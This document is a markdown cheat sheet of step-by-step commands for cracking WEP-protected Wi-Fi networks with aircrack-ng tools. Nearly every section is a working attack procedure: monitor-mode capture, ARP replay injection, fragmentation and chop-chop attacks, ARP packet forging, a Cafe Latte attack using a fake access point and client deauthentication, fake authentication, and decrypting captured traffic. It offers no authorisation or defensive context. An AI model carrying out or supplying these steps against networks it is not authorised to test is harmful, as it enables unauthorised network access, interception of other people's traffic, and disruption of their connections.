# WEP Attacks

WEP is an outdated and insecure encryption protocol. Cracking WEP involves capturing enough packets to guess the key.

## Initialization Vector (IV) Discovery

### 1) List available wireless interfaces on our host

```
iwconfig
```

### 2) Enable monitor mode

```
sudo airmon-ng start wlan0
```

### 3) Kill conflicting processes

```
sudo airmon-ng check kill
```

### 4) Broad scan wireless networks that use WEP

```
sudo airodump-ng wlan0mon
```

### 5) Scan a target with WEP and capture traffic

```
sudo airodump-ng -c NUM --bssid BSSID wlan0mon -w WEP
```

### 6) Terminate session and open captured file in Wireshark

IV is attached to the encrypted message as shown here:

## ARP Request Replay Attack

Generate enough unique IVs, capture them into a file, then crack the key.

### 1) Enable monitor mode

```
sudo airmon-ng start wlan0
```

Test to see if our interface is in monitor mode

```
iwconfig
```

### 2) Scan our target access point and capture traffic

Single target

```
sudo airodump-ng wlan0mon -c NUM -w WEP --bssid BSSID
```

Multiple targets

```
sudo airodump-ng wlan0mon -c NUM -w WEP
```

### 3) Launch the ARP request replay attack

On another terminal run:

```
sudo aireplay-ng -3 -b BSSID -h CLIENT_MAC_ADDRESS
```

### 4) Once enough ARP traffic is generated, attempt to crack the key with aircrack-ng

```
sudo aircrack-ng -b BSSID WEP.cap
```

## Fragmentation Attack



### 1) Enable monitor mode

```
sudo airmon-ng start wlan0
```
```
iwconfig
```

### 2) Scan our target access point and capture traffic

Single target

```
sudo airodump-ng wlan0mon -c NUM -w WEP --bssid BSSID
```

Multiple targets

```
sudo airodump-ng wlan0mon -c NUM -w WEP
```

### 3) Launch Fragmentation Attack

```
sudo aireplay-ng -5 -b BSSID -h CLIENT_MAC_ADDRESS wlan0mon
```

### 4) Analyze the capture file to identify the source and destination IP and MAC addresses.

```
tcpdump -s 0 -n -e -r replay_src-NUMS.cap
```

### 5) Once we have the required addresses, forge an ARP request

```
packetforge-ng -0 -a ACCESS_POINT_MAC_aDDRESS -h STATION_MAC_ADDRESS -k ACCESS_POINT_IP_ADDRESS -l _STATION_IP_ADDRESS -y PRGA_FILE.xor -w FORGED_ARP_CAPTURE.cap
```
**TIP:  If the packet we captured does not contain source or destination IP addresses, we can set the -k (access point's IP) option to 255.255.255.255 and the -l (station's IP) option to 255.255.255.255. This allows us to handle packets without specified IP addresses by designating them as broadcast addresses.**

### 6) Inject forged ARP request to target network to generate IVs

```
sudo aireplay-ng -2 -r FORGED_ARP_CAPTURE.cap -h SOURCE_MAC_ADDRESS wlan0mon
```

### 7) Launch an ARP request replay attack in a new terminal

```
sudo aireplay-ng -3 -b BSSID -h CLIENT_MAC_ADDRESS wlan0mon
```

### 8) Once enough packets have been gathered, crack the WEP key

```
aircrack-ng -b BSSID WEP.cap
```

## Korek Chop Chop Attack

### 1) Enable monitor mode

```
sudo airmon-ng start wlan0
```
```
iwconfig
```

### 2) Scan our target access point and capture traffic

Single target

```
sudo airodump-ng wlan0mon -c NUM -w WEP --bssid BSSID
```

Multiple targets

```
sudo airodump-ng wlan0mon -c NUM -w WEP
```

### 3) Launch Korek Chop Chop Attack

```
sudo aireplay-ng -4 -b BSSID -h CLIENT_MAC_ADDRESS wlan0mon
```

### 4) Analyze the decrypted packet to identify the source and destination IP address

```
tcpdump -s 0 -n -e -r replay_dec-NUM.cap
```

### 5) Forge an ARP request

```
packetforge-ng -0 -a ACCESS_POINT_MAC_ADDRESS -h STATION_MAC_ADDRESS -k ACCESS_POINT_IP_ADDRESS -l STATION_IP_ADDRESS -y PRGA_FILE.xor -w FORGED_ARP_REQUEST_CAPTURE.cap
```

### 6) Inject forged ARP packet into the target network to generate IVs

```
sudo aireplay-ng -2 -r FORGED_ARP_CAPTURE.cap -h SOURCE_MAC_ADDRESS wlan0mon
```

**Wait until enough packets have been generated in the airodump-ng output**

### 7) Accelerate the IV generation processes

In a new terminal

```
sudo aireplay-ng -3 -b BSSID -h SOURCE_MAC_ADDRESS wlan0mon
```

### 8) Crack the WEP key

```
aircrack-ng -b BSSID WEP.cap
```

**OR**

### 1) Capture only IVs

```
sudo airodump-ng wlan0mon -c NUM -w INITVECT --ivs
```

### 2) Crack the WEP Key using the Korek method

```
aircrack-ng -K INITVECT.ivs
```

### 3) Decrypt a WEP-encrypted file

```
airdecap-ng -w WEP_KEY_HEX WEP.cap
```

## Cafe Latte attack

### 1) Enable monitor mode

```
sudo airmon-ng start wlan0mon
```
```
iwconfig
```

### 2) Scan our target access point and capture traffic

Single target

```
sudo airodump-ng wlan0mon -c NUM -w WEP --bssid BSSID
```

Multiple targets

```
sudo airodump-ng wlan0mon -c NUM -w WEP
```

### 3) Launch Cafe Latte Attack

Second terminal

```
sudo aireplay-ng -6 -D -b BSSID -h CLIENT_MAC_ADDRESS wlan0mon
```

### 4) Launch a fake access point

Third terminal

```
sudo airbase-ng -c TARGET_CHANNEL_NUM -a TARGET_AP_BSSID -e "OUR_ESSID" wlan0mon -W 1 -L
```

### 5) Deauthenticate the station

Fourth terminal

```
sudo aireplay-ng -0 10 -a TARGET_AP_BSSID -c CLIENT_MAC_ADDRESS wlan0mon
```

### 6) Once enough generated packets, crack the WEP key

```
aircrack-ng -b BSSID WEP.cap
```

**TIP: While executing the Cafe Latte attack, if no ARP packets are generated, it is recommended to rerun the deauthentication attack using "aireplay-ng" then immediately execute the "airbase-ng" command.**

## WEP access point attacks without clients

### 1) Scan target network and capture communications

First terminal

```
sudo airodump-ng -c NUM --bssid BSSID wlan0mon -w WEP
```

### 2) Fake Authentication attack

Second terminal

```
sudo aireplay-ng -1 1000 -o 1 -q 5 -e ESSID -a BSSID -h ATTACKER_MAC_ADDRESS wlan0mon
```

### 3) Initiate either a Fragmentation or a Korek Chop Chop Attack

```
sudo aireplay-ng -4 -b BSSID -h ATTACKER_MAC_ADDRESS wlan0mon
```

### 4) Forge an ARP packet

```
packetforge-ng -0 -a BSSID -h ATTACKER_MAC_ADDRESS -k GUESSED_DESTINATION_IP -l GUESSED_SOURCE_IP -y PRGA_FILE.xor -w FORGED_ARP_CAPTURE.cap
```

### 5) Inject it back into the network

```
sudo aireplay-ng -2 -r FORGED_ARP_CAPTURE.cap wlan0mon
```

### 6) After a few moments of generated IVs, crack the WEP key

```
sudo aircrack-ng -b BSSID WEP.cap
```

## WEP Decryption


### 1) Capture packets

    airodump-ng --bssid BSSID -c CHANNEL -w capture wlan0mon

### 2) Attempt to crack the WEP key using captured packets

    aircrack-ng capture*.cap

After capturing enough packets, you successfully crack the WEP key and gain access to the network.

### 3) Now with the correct key, decrypt any WEP-encrypted data captured during the session

```
airdecap-ng -w WEP_KEY_HEX WEP.cap
```
